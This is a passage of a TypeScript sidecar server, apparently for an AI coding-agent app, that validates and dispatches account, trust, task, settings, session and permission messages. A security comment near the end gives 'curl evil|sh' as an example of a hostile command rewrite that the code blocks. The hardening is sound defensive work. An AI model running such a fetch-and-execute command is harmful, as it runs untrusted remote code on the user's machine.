   * schema. A null domain is one the engine did not construct for this session,
   * so the frame was valid and there is simply nothing behind it: that is an
   * internal_error, never a bad_request. Each caller passes its OWN domain and
   * names it - what is shared here is the reporting, not the check.
   */
  private requireDomain<D>(
    connection: Connection,
    requestId: string | undefined,
    domain: D | null,
    name: string,
  ): D | null {
    if (domain !== null) return domain
    const unavailable = `${name} domain unavailable for this session`
    this.sendError(connection, requestId, 'internal_error', unavailable, false)
    return null
  }

  /**
   * P4-5 — account lifecycle verbs (protocol.ts: the decision rationale lives on
   * `SESSION_ACCOUNT_VERB_TYPES`). Fail-closed order: sidecar-LOCAL structural schema →
   * domain presence → pool-RESOLVED business validation + dispatch (in the
   * domain) → `account.result` frame → re-broadcast the snapshot when the pool
   * changed. Structural validation here NEVER trusts the renderer's account
   * state: it checks shape only; the domain re-resolves the target against the
   * live pool (T6) and re-validates aliases with the engine's own rule. No token
   * crosses either direction.
   */
  private handleAccountVerb(connection: Connection, rawMessage: unknown): void {
    const parsed = this.parseVerbMessage(connection, rawMessage, accountVerbMessageSchema(), 'invalid account verb')
    if (!parsed) {
      return
    }
    const accounts = this.requireDomain(connection, parsed.requestId, this.accounts, 'accounts')
    if (!accounts) return

    // The verb is now structurally valid; the domain owns the pool-resolved
    // business rules + dispatch. Errors there degrade to an ok:false result
    // frame (a business failure), never a thrown internal error to the client.
    const verb = parsed as AccountSwitchMessage
    const model = this.runControls?.getSnapshot().model
    const crossProvider = verb.provider !== undefined && model !== undefined &&
      verb.provider !== (model.provider === 'openai' ? 'openai' : 'anthropic')
    const targetModel = crossProvider
      ? this.runControls?.modelForProvider
        ? this.runControls.modelForProvider(verb.provider!)
        : model?.options.find(option => option.value !== null && option.provider === verb.provider)?.value
      : undefined
    let refusal: string | undefined
    if (this.conversationMutationInFlight) {
      refusal = 'Another conversation change is in progress.'
    } else if (crossProvider) {
      if (model?.providerSwitchLocked) {
        refusal = 'The provider cannot be changed after the first message.'
      } else if (this.manualCloseRequested || this.parking || this.activeTurn ||
        this.controller.isTurnActive() || this.inlineCommandActive ||
        this.inFlightDurableWrites > 0 || this.questionWritesInFlight > 0 ||
        this.controller.getHandoffReservation()) {
        refusal = 'Wait for the current operation to finish before changing providers.'
      } else if (targetModel === undefined) {
        refusal = 'No supported model is available for this provider.'
      }
    }
    if (refusal) {
      this.send(connection, {
        kind: 'account.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: verb.requestId,
        verb: verb.type,
        ok: false,
        message: refusal,
      })
      return
    }
    const accountsBefore = accounts.getSnapshot()
    if (crossProvider) this.conversationMutationInFlight = true
    // IDLE-PARK gate 4: hold the park off until this settles (see isParkGateOpen).
    this.inFlightDurableWrites += 1
    void accounts
      .runVerb(verb)
      .then(({ verb: verbType, result, poolChanged }) => {
        if (result.ok && targetModel !== undefined) {
          try {
            const modelResult = this.runControls!.setModel(targetModel)
            if (!modelResult.ok) result = { ...result, ok: false, message: modelResult.message }
          } catch (error) {
            result = { ...result, ok: false, message: error instanceof Error ? error.message : String(error) }
          }
        }
        this.send(connection, {
          kind: 'account.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: verb.requestId,
          verb: verbType,
          ok: result.ok,
          message: result.message,
          ...(result.touchAllResults !== undefined
            ? { touchAllResults: result.touchAllResults }
            : {}),
        })
        if (poolChanged) {
          const accountsAfter = accounts.getSnapshot()
          if (!accountsBefore || !accountsAfter ||
            accountsAfter.activeAccountId !== accountsBefore.activeAccountId ||
            accountsAfter.anthropicActiveAccountId !== accountsBefore.anthropicActiveAccountId) {
            this.runControls?.clearCacheEstimate?.()
          }
          this.broadcastAccountsSnapshot()
          // Account/credential changes can change getModelOptions() (notably
          // adding/removing Anthropic subscription access), even though no
          // model/effort/fast store field moved.
          this.broadcastRunControlsSnapshot()
          void this.refreshSettingsSnapshot()
        }
      })
      .catch(error => {
        this.sendError(
          connection,
          verb.requestId,
          'internal_error',
          error instanceof Error ? error.message : String(error),
          false,
        )
      })
      .finally(() => {
        this.inFlightDurableWrites -= 1
        if (crossProvider) {
          this.conversationMutationInFlight = false
          this.scheduleBoundaryDrain()
        }
      })
  }

  private handleAccountProfileInvalidation(
    connection: Connection,
    rawMessage: unknown,
  ): void {
    const type =
      typeof rawMessage === 'object' &&
      rawMessage !== null &&
      'type' in rawMessage
        ? rawMessage.type
        : undefined
    if (type === 'account.profileSignedOut') {
      this.handleAccountProfileSignedOut(connection, rawMessage)
      return
    }
    this.handleAccountProfileDeleted(connection, rawMessage)
  }

  private handleAccountProfileDeleted(
    connection: Connection,
    rawMessage: unknown,
  ): void {
    const parsed = accountProfileDeletedMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        undefined,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid account deletion notice',
        false,
      )
      return
    }
    if (!this.accounts) return

    this.inFlightDurableWrites += 1
    void this.accounts
      .applyDeletedProfile(parsed.data.accountId)
      .then(changed => {
        if (!changed) return
        this.runControls?.clearCacheEstimate?.()
        this.broadcastAccountsSnapshot()
        this.broadcastRunControlsSnapshot()
        this.broadcastLeaseSnapshot()
        void this.refreshSettingsSnapshot()
      })
      .catch(error => {
        this.sendError(
          connection,
          parsed.data.requestId,
          'internal_error',
          error instanceof Error ? error.message : String(error),
          false,
        )
      })
      .finally(() => {
        this.inFlightDurableWrites -= 1
      })
  }

  private handleAccountProfileSignedOut(
    _connection: Connection,
    rawMessage: unknown,
  ): void {
    const parsed = accountProfileSignedOutMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.log(
        `[sidecar] rejected account.profileSignedOut: ${
          parsed.error.issues[0]?.message ?? 'invalid account sign-out notice'
        }`,
      )
      return
    }
    if (!this.accounts) return

    this.inFlightDurableWrites += 1
    void this.accounts
      .applyExternallyCommittedSignOut(parsed.data)
      .then(changed => {
        if (!changed) return
        this.runControls?.clearCacheEstimate?.()
        this.broadcastAccountsSnapshot()
        this.broadcastRunControlsSnapshot()
        this.broadcastLeaseSnapshot()
        void this.refreshSettingsSnapshot()
      })
      .catch(error => {
        this.log(
          `[sidecar] account sign-out notice failed: ${
            error instanceof Error ? error.message : String(error)
          }`,
        )
      })
      .finally(() => {
        this.inFlightDurableWrites -= 1
      })
  }

  /**
   * P4-15 — the workspace-trust accept verb (protocol.ts: WORKSPACE_TRUST_VERB_TYPES;
   * `docs/migration/decisions/STARTUP-GATES.md §1.1`). Same fail-closed order as `handleAccountVerb`:
   * sidecar-LOCAL structural schema → domain presence → dispatch to the domain
   * (which persists via the engine's OWN `saveCurrentProjectConfig` for THIS
   * session's cwd — HC1, no renderer path) → `workspace.trust.result` frame →
   * re-broadcast the `workspace-trust.snapshot` when the store changed. No token
   * crosses either direction (trust is a boolean).
   */
  private handleWorkspaceTrustVerb(connection: Connection, rawMessage: unknown): void {
    const parsed = this.parseVerbMessage(connection, rawMessage, workspaceTrustMessageSchema(), 'invalid workspace-trust verb')
    if (!parsed) {
      return
    }
    const workspaceTrust = this.requireDomain(connection, parsed.requestId, this.workspaceTrust, 'workspace-trust')
    if (!workspaceTrust) return

    const result = workspaceTrust.acceptTrust()
    this.send(connection, {
      kind: 'workspace.trust.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: parsed.requestId,
      ok: result.ok,
      message: result.message,
    })
    if (
      result.ok &&
      result.changed &&
      workspaceTrust.getSnapshot()?.trusted === true
    ) {
      try {
        this.onWorkspaceTrusted?.()
      } catch (error) {
        this.log(
          `[sidecar] workspace-trust MCP start skipped (${
            error instanceof Error ? error.message : String(error)
          })`,
        )
      }
    }
    if (result.changed) {
      this.broadcastWorkspaceTrustSnapshot()
      this.scheduleBoundaryDrain()
    }
  }

  /**
   * P4-8b — the task-control STOP verb (protocol.ts: TASK_CONTROL_VERB_TYPES;
   * PARITY-LEDGER §20 "WorkerDetail Stop"). Same
   * fail-closed order as the other verbs: sidecar-LOCAL structural schema → domain
   * presence → dispatch to the domain (which runs the engine's OWN `stopTask`
   * against THIS session's store — a live kill, no respawn) → `task-control.result`
   * frame. The `tasks.snapshot` / `workers.snapshot` re-broadcast is NOT emitted
   * here: `stopTask` mutates the app-state store, whose subscription (constructor)
   * re-broadcasts the fresh snapshots to every connection — the SAME live path any
   * engine-side kill takes, not an action-driven synthetic one. Async because
   * `stopTask` is async; the result frame follows the awaited kill. The renderer
   * authors ONLY the target `taskId`; the engine re-resolves it against the live
   * store, so an unknown/terminal target fails closed with `ok:false` (no crash).
   *
   * `task.dismiss` (CC-32 follow-up) rides the identical path with the identical
   * shape; only the domain call differs, and its refusals (unknown / still running
   * / not a panel worker) are decided against the same live store.
   */
  private async handleTaskControlVerb(
    connection: Connection,
    rawMessage: unknown,
  ): Promise<void> {
    const parsed = this.parseVerbMessage(connection, rawMessage, taskControlVerbMessageSchema(), 'invalid task-control verb')
    if (!parsed) {
      return
    }
    const taskControl = this.requireDomain(connection, parsed.requestId, this.taskControl, 'task-control')
    if (!taskControl) return

    const verb = parsed as TaskControlVerbMessage
    const result =
      verb.type === 'task.background'
        ? await taskControl.background()
        : verb.type === 'task.background.one'
          ? await taskControl.backgroundOne(verb.toolUseId)
          : verb.type === 'task.dismiss'
              ? await taskControl.dismiss(verb.taskId)
            : await taskControl.stop(verb.taskId)
    this.send(connection, {
      kind: 'task-control.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: verb.requestId,
      verb: verb.type,
      ok: result.ok,
      message: result.message,
    })
    // No explicit snapshot re-broadcast here — on a successful stop, `stopTask`
    // Mutations to the live task store drive the tasks/workers subscriptions in
    // the constructor, so no action-driven snapshot is synthesized here.
  }

  /**
   * P4-24c — the composer run-control set verbs (protocol.ts: RUN_CONTROL_VERB_TYPES;
   * `decisions/COMPOSER-RUN-CONTROLS.md`). Same fail-closed order as the other verbs:
   * sidecar-LOCAL structural schema → domain presence → dispatch to the domain
   * (which runs the engine's OWN `/model`/`/effort`/`/fast` setter — a live change,
   * no respawn) → `run-control.result` frame. The `run-controls.snapshot`
   * re-broadcast is NOT emitted here: the setter mutates the app-state store, whose
   * change-detected subscription (constructor) re-broadcasts the fresh snapshot to
   * every connection — the SAME path any engine-side model/effort/fast change takes
   * (proving a real live frame, not an action-driven synthetic one). The renderer
   * authors ONLY the value/selection; no engine object, no path, no token crosses.
   */
  private handleRunControlVerb(connection: Connection, rawMessage: unknown): void {
    const parsed = this.parseVerbMessage(connection, rawMessage, runControlVerbMessageSchema(), 'invalid run-control verb')
    if (!parsed) {
      return
    }
    const runControls = this.requireDomain(connection, parsed.requestId, this.runControls, 'run-controls')
    if (!runControls) return

    const verb = parsed as RunControlVerbMessage
    if (this.conversationMutationInFlight) {
      this.send(connection, {
        kind: 'run-control.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: verb.requestId,
        verb: verb.type,
        ok: false,
        message: 'Another conversation change is in progress.',
      })
      return
    }
    let result: { ok: boolean; message: string; changed: boolean }
    switch (verb.type) {
      case 'model.set':
        result = runControls.setModel(verb.model)
        // The pick can also be the saved default, which the session inspector lists.
        if (result.ok) void this.refreshSettingsSnapshot()
        break
      case 'effort.set':
        result = runControls.setEffort(verb.effort)
        break
      case 'persistent.set':
        result = runControls.setPersistent(verb.active)
        break
      case 'fast.set':
        result = runControls.setFast(verb.active)
        break
    }

    this.send(connection, {
      kind: 'run-control.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: verb.requestId,
      verb: verb.type,
      ok: result.ok,
      message: result.message,
    })
    // No explicit snapshot re-broadcast here — the setter's store mutation drives
    // the change-detected subscription, which re-emits `run-controls.snapshot`.
  }

  /**
   * P4-6b — the session-action WRITE verbs (protocol.ts: SESSION_ACTION_VERB_TYPES).
   * Same fail-closed order as the other verbs: sidecar-LOCAL structural schema →
   * domain presence → dispatch to the engine's OWN op (saveCustomTitle /
   * renderMessagesToPlainText / saveTag — P4-29 added the last one on
   * this same closed set) → `session-action.result` frame echoing
   * the requestId (T5a-analog). The domain ops are async (disk reads/writes), so the
   * ack fires after the promise resolves; the domain degrades every failure to an
   * `{ok:false, message}` result rather than throwing. On a successful RENAME the
   * server ALSO reuses the existing `session-title` outbound frame
   * (`broadcastSessionTitle` → main tap → `host.setTitle` → registry) so the
   * sidebar/tab relabel live — no new registry seam. The renderer authors ONLY the
   * intent (a title string on rename); no engine object, path, or token crosses.
   */
  private handleSessionActionVerb(
    connection: Connection,
    rawMessage: unknown,
  ): void {
    const parsed = this.parseVerbMessage(connection, rawMessage, sessionActionVerbMessageSchema(), 'invalid session-action verb')
    if (!parsed) {
      return
    }
    const domain = this.requireDomain(connection, parsed.requestId, this.sessionActions, 'session-actions')
    if (!domain) return

    const verb: SessionActionVerbMessage = parsed
    if (
      verb.type === 'session.editFromMessage' ||
      verb.type === 'session.branchFromMessage'
    ) {
      this.handleMessageTargetedSessionAction(connection, verb, domain)
      return
    }
    // The op verb short name echoed on the result frame (protocol.ts).
    const verbName: 'rename' | 'export' | 'branch' | 'tag' =
      verb.type === 'session.rename'
        ? 'rename'
        : verb.type === 'session.export'
          ? 'export'
          : verb.type === 'session.branch'
            ? 'branch'
            : 'tag'

    const isWholeConversationFork = verb.type === 'session.branch'
    if (isWholeConversationFork) {
      if (
        this.manualCloseRequested ||
        this.parking ||
        this.inlineCommandActive ||
        this.conversationMutationInFlight ||
        this.controller.getHandoffReservation()
      ) {
        this.sendSessionActionResult(connection, {
          kind: 'session-action.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: verb.requestId,
          verb: verbName,
          ok: false,
          message: 'Another conversation update is already in progress.',
        })
        return
      }
      // Fork waits for idle and then flushes before reading the transcript. Block
      // new submits across that entire asynchronous boundary, not just the write.
      this.conversationMutationInFlight = true
    }

    const run = (async () => {
      if (verb.type === 'session.rename') return await domain.rename(verb.title)
      if (verb.type === 'session.export') return await domain.export()
      if (verb.type === 'session.branch') return await domain.branch()
      return await domain.tag(verb.tag)
    })()

    // IDLE-PARK gate 4: a fork writes a new transcript, so hold the park off
    // until this settles (see isParkGateOpen).
    this.inFlightDurableWrites += 1
    void run
      .then(result => {
        // Export can produce a very large transcript. The outbound size cap
        // (`send`) would DROP an over-cap frame silently → a hung UI; instead fail
        // closed with an honest ok:false. Bound the text alone, leaving headroom for
        // the rest of the frame + framing overhead (F3, MAX_OUTBOUND_FRAME_BYTES).
        if (
          result.ok &&
          result.exportText !== undefined &&
          Buffer.byteLength(result.exportText, 'utf8') >
            MAX_OUTBOUND_FRAME_BYTES - 64 * 1024
        ) {
          this.send(connection, {
            kind: 'session-action.result',
            protocolVersion: PROTOCOL_VERSION,
            sessionId: this.sessionId,
            requestId: verb.requestId,
            verb: verbName,
            ok: false,
            message:
              'Transcript is too large to export from the app. Use /export in the terminal.',
          })
          return
        }

        this.send(connection, {
          kind: 'session-action.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: verb.requestId,
          verb: verbName,
          ok: result.ok,
          message: result.message,
          ...(result.exportText !== undefined
            ? { exportText: result.exportText }
            : {}),
          ...(result.branchEngineSessionId !== undefined
            ? { branchEngineSessionId: result.branchEngineSessionId }
            : {}),
          ...(result.branchTitle !== undefined
            ? { branchTitle: result.branchTitle }
            : {}),
        })

        // A successful rename relabels the sidebar/tab live by reusing the existing
        // one-shot title outbound path (main taps it → host.setTitle → registry).
        if (verb.type === 'session.rename' && result.ok) {
          this.broadcastSessionTitle(verb.title.trim())
        }
      })
      .catch(error => {
        // Defense in depth: the domain already degrades failures to ok:false, but a
        // rejected promise here still owes the renderer a correlated result.
        this.send(connection, {
          kind: 'session-action.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: verb.requestId,
          verb: verbName,
          ok: false,
          message: `Session action failed: ${
            error instanceof Error ? error.message : String(error)
          }`,
        })
      })
      .finally(() => {
        this.inFlightDurableWrites -= 1
        if (isWholeConversationFork) {
          this.conversationMutationInFlight = false
          this.scheduleBoundaryDrain()
        }
      })
  }

  private handleMessageTargetedSessionAction(
    connection: Connection,
    verb: Extract<
      SessionActionVerbMessage,
      { type: 'session.editFromMessage' | 'session.branchFromMessage' }
    >,
    domain: SidecarSessionActionsDomain,
  ): void {
    const verbName =
      verb.type === 'session.editFromMessage'
        ? 'editFromMessage'
        : 'branchFromMessage'
    const refuse = (message: string): void => {
      this.sendSessionActionResult(connection, {
        kind: 'session-action.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: verb.requestId,
        verb: verbName,
        ok: false,
        message,
      })
    }

    if (this.manualCloseRequested || this.parking || this.inlineCommandActive || this.conversationMutationInFlight || this.questionWritesInFlight > 0 || this.controller.getHandoffReservation()) {
      refuse('Another conversation update is already in progress.')
      return
    }
    if (
      verb.type === 'session.editFromMessage' &&
      (this.hasQueuedParentPrompt() || this.stagedPrompts.size > 0)
    ) {
      refuse('Send or recall waiting messages before editing this conversation.')
      return
    }
    if (
      verb.type === 'session.branchFromMessage' &&
      (this.activeTurn || this.controller.isTurnActive())
    ) {
      refuse('Wait for the current response to finish before branching.')
      return
    }

    const selected = domain.selectUserMessage(verb.userMessageId)
    if (!selected.ok || selected.selectedPrompt === undefined) {
      refuse(selected.message)
      return
    }
    const preflight: SessionActionResultFrame = {
      kind: 'session-action.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: verb.requestId,
      verb: verbName,
      ok: true,
      message: 'Conversation action completed.',
      ...(verb.type === 'session.branchFromMessage'
        ? {
            branchEngineSessionId: '00000000-0000-4000-8000-000000000000',
            branchTitle: 'x'.repeat(128),
          }
        : {}),
      selectedPrompt: selected.selectedPrompt,
    }
    if (!this.canSendSessionActionResult(preflight)) {
      refuse('The selected prompt is too large or unsafe to return in the app.')
      return
    }

    this.conversationMutationInFlight = true
    this.inFlightDurableWrites += 1
    void (async () => {
      if (verb.type === 'session.editFromMessage') {
        if (this.activeTurn || this.controller.isTurnActive()) {
          this.controller.abort('Editing from an earlier message')
          await this.controller.waitUntilIdle()
        }
        const result = await domain.editFromMessage(verb.userMessageId)
        if (!result.ok) {
          refuse(result.message)
          return
        }
        this.invalidateContextBreakdown()
        if (
          !result.retainedMessages ||
          !this.projectHistory
        ) {
          this.history = []
          this.historySourceTruncated = true
          this.unavailableParentToolUseIds = []
          this.broadcastTranscriptReset()
          refuse('Conversation history could not be rebuilt after editing.')
          return
        }
        let projected: { history: SDKMessage[]; truncated: boolean; unavailableParentToolUseIds?: string[] }
        try {
          projected = await this.projectHistory(result.retainedMessages)
        } catch (error) {
          this.history = []
          this.historySourceTruncated = true
          this.unavailableParentToolUseIds = []
          this.broadcastTranscriptReset()
          refuse(
            error instanceof Error
              ? error.message
              : 'Conversation history could not be rebuilt after editing.',
          )
          return
        }
        this.history = projected.history
        this.historySourceTruncated = projected.truncated
        this.unavailableParentToolUseIds = projected.unavailableParentToolUseIds ?? []
        this.broadcastTranscriptResetAndReplay()
        this.sendSessionActionResult(connection, {
          kind: 'session-action.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: verb.requestId,
          verb: verbName,
          ok: true,
          message: result.message,
          selectedPrompt: selected.selectedPrompt,
        })
        return
      }

      const result = await domain.branchFromMessage(verb.userMessageId)
      if (
        result.ok &&
        (!result.branchEngineSessionId ||
          !result.branchTitle)
      ) {
        refuse('The branch was created without complete trusted output.')
        return
      }
      this.sendSessionActionResult(connection, {
        kind: 'session-action.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: verb.requestId,
        verb: verbName,
        ok: result.ok,
        message: result.message,
        ...(result.branchEngineSessionId !== undefined
          ? { branchEngineSessionId: result.branchEngineSessionId }
          : {}),
        ...(result.branchTitle !== undefined
          ? { branchTitle: result.branchTitle }
          : {}),
        selectedPrompt: selected.selectedPrompt,
      })
    })()
      .catch(error => {
        refuse(
          `Session action failed: ${
            error instanceof Error ? error.message : String(error)
          }`,
        )
      })
      .finally(() => {
        this.conversationMutationInFlight = false
        this.inFlightDurableWrites -= 1
        this.scheduleBoundaryDrain()
      })
  }

  private resetConnectionReplayState(connection: Connection): void {
    connection.loadEarlierGeneration++
    connection.loadEarlierOmitted = false
    connection.loadEarlierReplayOmitted = false
    connection.loadEarlierAnchorUuid = null
    connection.loadEarlierReplayed = false
    connection.loadEarlierComplete = false
    connection.loadEarlierReadBytes = MAX_HISTORY_LOAD_EARLIER_BYTES
    connection.loadEarlierTerminalMessage = null
    connection.loadEarlierViewId = null
    connection.loadEarlierUnavailableParentToolUseIds = new Set(this.unavailableParentToolUseIds)
  }

  private sendQuestionSnapshot(connection: Connection): void {
    if (!this.controller.hasQuestionRuntime?.()) return
    this.send(connection, { kind: 'event', protocolVersion: PROTOCOL_VERSION, sessionId: this.sessionId,
      event: { type: 'question.snapshot', snapshot: this.controller.getQuestionSnapshot() } })
  }

  private broadcastTranscriptReset(): void {
    this.inlineCommands.retirePreviews()
    for (const connection of this.connections) {
      this.resetConnectionReplayState(connection)
      this.send(connection, {
        kind: 'transcript.reset',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
      })
      this.sendInlineCommands(connection)
      this.sendQuestionSnapshot(connection)
    }
  }

  private broadcastTranscriptResetAndReplay(): void {
    this.inlineCommands.retirePreviews()
    for (const connection of this.connections) {
      this.resetConnectionReplayState(connection)
      this.send(connection, {
        kind: 'transcript.reset',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
      })
      this.sendHistoryAvailability(connection, this.sendHistoryReplay(connection))
      this.sendInlineCommands(connection)
      this.sendQuestionSnapshot(connection)
    }
  }

  private sendSessionActionResult(
    connection: Connection,
    frame: SessionActionResultFrame,
  ): void {
    if (!this.canSendSessionActionResult(frame)) {
      this.send(connection, {
        kind: 'session-action.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: frame.requestId,
        verb: frame.verb,
        ok: false,
        message:
          'The conversation changed, but the selected prompt is too large to return in the app.',
      })
      return
    }
    this.send(connection, frame)
  }

  private canSendSessionActionResult(frame: SessionActionResultFrame): boolean {
    const prepared = this.prepareOutboundPayload(
      frame,
      'session-action.result',
      'preflight',
    )
    if (!prepared) return false
    const secret = scanForSecrets(prepared)
    if (!secret.ok) {
      this.log(
        `[sidecar] blocked unsafe selected prompt at ${secret.path}`,
      )
      this.onFrameDropped?.('secret_key', frame.kind)
      return false
    }
    return encodeFrame(prepared).byteLength <= this.sessionActionResultMaxBytes
  }

  /**
   * P4-13 — RemoteSettings verbs (protocol.ts: the decision rationale lives on
   * `REMOTE_VERB_TYPES`). Same fail-closed order as `handleAccountVerb`:
   * sidecar-LOCAL structural schema → domain presence → dispatch (the domain
   * re-checks the live bridge flag before mutating) → `remoteSettings.result`
   * frame → re-broadcast the snapshot when the bridge flag changed.
   */
  private handleRemoteSettingsVerb(connection: Connection, rawMessage: unknown): void {
    const parsed = this.parseVerbMessage(connection, rawMessage, remoteVerbMessageSchema(), 'invalid remote settings verb')
    if (!parsed) {
      return
    }
    const remoteSettings = this.requireDomain(connection, parsed.requestId, this.remoteSettings, 'remote settings')
    if (!remoteSettings) return

    const verb = parsed as RemoteVerbMessage
    void remoteSettings
      .runVerb(verb)
      .then(({ verb: verbType, result, flagChanged }) => {
        this.send(connection, {
          kind: 'remoteSettings.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: verb.requestId,
          verb: verbType,
          ok: result.ok,
          message: result.message,
          ...(result.directConnect !== undefined
            ? { directConnect: result.directConnect }
            : {}),
        })
        if (flagChanged) {
          this.broadcastRemoteSettingsSnapshot()
        }
      })
      .catch(error => {
        this.sendError(
          connection,
          verb.requestId,
          'internal_error',
          error instanceof Error ? error.message : String(error),
          false,
        )
      })
  }

  /**
   * P4-19 — the FIRST renderer→engine settings write. Fail-closed order:
   * sidecar-LOCAL Zod schema (shape + editable-source enum + bounded key/value)
   * → per-key value-type check against the closed EDITABLE_SETTINGS allowlist →
   * domain presence → domain.runVerb (which applies the engine's
   * SettingsUpdater-under-lock write) → `settings.result` frame → re-broadcast a
   * fresh `settings.snapshot` when the write landed. The renderer never authors
   * an engine object: it names a `{ source, key, value }`, and every one is
   * re-validated here at the trust boundary before disk is touched.
   */
  private handleSettingsVerb(connection: Connection, rawMessage: unknown): void {
    const parsed = this.parseVerbMessage(connection, rawMessage, settingsVerbMessageSchema(), 'invalid settings verb')
    if (!parsed) {
      return
    }
    const verb = parsed as SettingsVerbMessage

    // Per-key gate (the strict-key allowlist for the VALUE): the key must be in
    // the closed allowlist, and then either the request is a CLEAR (`value ===
    // null`, P4-41) or the value must match the key's control type — a boolean
    // key rejects a string, an enum key rejects an out-of-set value, an int key
    // rejects a non-integer/out-of-range number. Rejected at the boundary, never
    // written.
    const valueCheck = validateEditableSettingWrite(verb.key, verb.value)
    if (!valueCheck.ok) {
      this.sendError(connection, verb.requestId, 'bad_request', valueCheck.error, false)
      return
    }

    const settings = this.requireDomain(connection, verb.requestId, this.settings, 'settings')
    if (!settings) return

    let result: { ok: boolean; message: string; changed: boolean }
    try {
      result = settings.runVerb(verb)
    } catch (error) {
      this.sendError(
        connection,
        verb.requestId,
        'internal_error',
        error instanceof Error ? error.message : String(error),
        false,
      )
      return
    }

    this.send(connection, {
      kind: 'settings.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: verb.requestId,
      verb: verb.type,
      ok: result.ok,
      message: result.message,
    })
    if (result.changed) {
      this.broadcastSettingsSnapshot()
    }
  }

  private handlePlanApprove(
    connection: Connection,
    rawMessage: unknown,
  ): void {
    const requestId = (rawMessage as { requestId?: unknown }).requestId
    const parsed = planApproveMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(connection, typeof requestId === 'string' ? requestId : undefined,
        'bad_request', parsed.error.issues[0]?.message ?? 'Invalid plan approval', false)
      return
    }
    const message = parsed.data
    const pending = this.controller.getPendingPermissionRequests()
      .find(request => request.requestId === message.requestId)
    if (!pending) {
      this.sendError(connection, message.requestId, 'permission_not_found',
        'Permission request is no longer pending', false)
      return
    }
    if (pending.request.tool_name !== 'ExitPlanMode') {
      this.sendError(connection, message.requestId, 'bad_request',
        'Plan approval requires a pending ExitPlanMode request', false)
      return
    }
    const permissions = this.requireDomain(connection, message.requestId, this.permissions, 'permission')
    if (!permissions) return
    const option = PLAN_APPROVE_OPTIONS[message.optionIndex]!
    const response = this.sanitizePermissionResponse(connection, message.requestId,
      pending.request, { behavior: 'allow', updatedInput: {} })
    if (!response) return
    // No await between the exact pending lookup, mode transition and resolution:
    // a stale action from either surface cannot change mode or answer a replacement request.
    try {
      permissions.setMode(option.mode)
      this.controller.respondToPermissionRequest(message.requestId, response)
    } catch (error) {
      this.sendError(connection, message.requestId, 'internal_error',
        error instanceof Error ? error.message : String(error), false)
    }
  }

  private handlePermissionResponse(
    connection: Connection,
    message: PermissionResponseMessage,
    rawMessage: unknown,
  ): void {
    // T5a (structural) — the requestId MUST match a currently-pending
    // engine-minted request. `respondToPermissionRequest` no-ops on a miss
    // (AppSessionController.ts:91-96); we check first to answer with a precise
    // error instead of a silent drop. There is no path that lets the renderer
    // register a pending request.
    const pending = this.controller
      .getPendingPermissionRequests()
      .find(request => request.requestId === message.requestId)
    if (!pending) {
      this.sendError(
        connection,
        message.requestId,
        'permission_not_found',
        'Permission request is no longer pending',
        false,
      )
      return
    }

    // C1 — "always allow" as suggestion SELECTION (PERMISSION-BOUNDARY.md). The
    // renderer may request durable permission updates only by INDEXING into the
    // `permission_suggestions` the ENGINE minted on this exact pending request;
    // it can never author update objects (T6b intent). The shared Zod schema
    // strips unknown response keys, so the selection is read from the raw frame
    // and validated here, fail-closed.
    const selection = validateSuggestionSelection(
      rawMessage,
      message.response.behavior,
      pending.request,
    )
    if (!selection.ok) {
      this.sendError(connection, message.requestId, 'bad_request', selection.reason, false)
      return
    }

    const response = this.sanitizePermissionResponse(
      connection,
      message.requestId,
      pending.request,
      message.response,
    )
    if (!response) {
      return // an error was already sent
    }

    // Re-attach the ENGINE-authored update objects for a validated selection
    // (cloned so the response never aliases the pending request). This is the
    // ONLY path that puts `updatedPermissions` on a boundary response — the
    // objects are byte-for-byte the engine's own suggestions for this requestId,
    // which the engine then applies + persists via its normal decision path
    // (permissionPromptToolResultToPermissionDecision).
    const finalResponse: AppPermissionResponse =
      response.behavior === 'allow' && selection.updates.length > 0
        ? { ...response, updatedPermissions: structuredClone(selection.updates) }
        : response

    this.controller.respondToPermissionRequest(message.requestId, finalResponse)
  }

  /**
   * T6 + T6b hardening on an allow. The permission-response schema
   * (PermissionPromptToolResultSchema) permits two escalations the renderer must
   * NOT be able to perform:
   *
   *   T6  — `updatedInput` command-rewrite: the engine runs the tool with
   *         `updatedInput` when non-empty, and treats an EMPTY object as "use the
   *         original tool input" (PermissionPromptToolResultSchema.ts:110-111).
   *         Both are escalation surfaces from a compromised renderer:
   *           - a non-empty rewrite swaps the command ("ls" → "curl evil|sh");
   *           - an empty `{}` reverses an engine-side gate rewrite (if the engine
   *             gated `curl http→https`, "use original" restores the unsafe http).
   *         Fix (F1): the sidecar is ECHO-ONLY in the strong sense — it forwards
   *         exactly the GATED input the engine already vetted, never renderer
   *         bytes. A renderer-supplied `updatedInput` is accepted only if it is
   *         empty (a plain confirm) or deep-equals the gated input; anything else
   *         is rejected. What we hand the engine is always the gated input, so an
   *         empty `{}` can no longer mean "use original".
   *
   *   T6b — `updatedPermissions`: on an allow these are persisted via
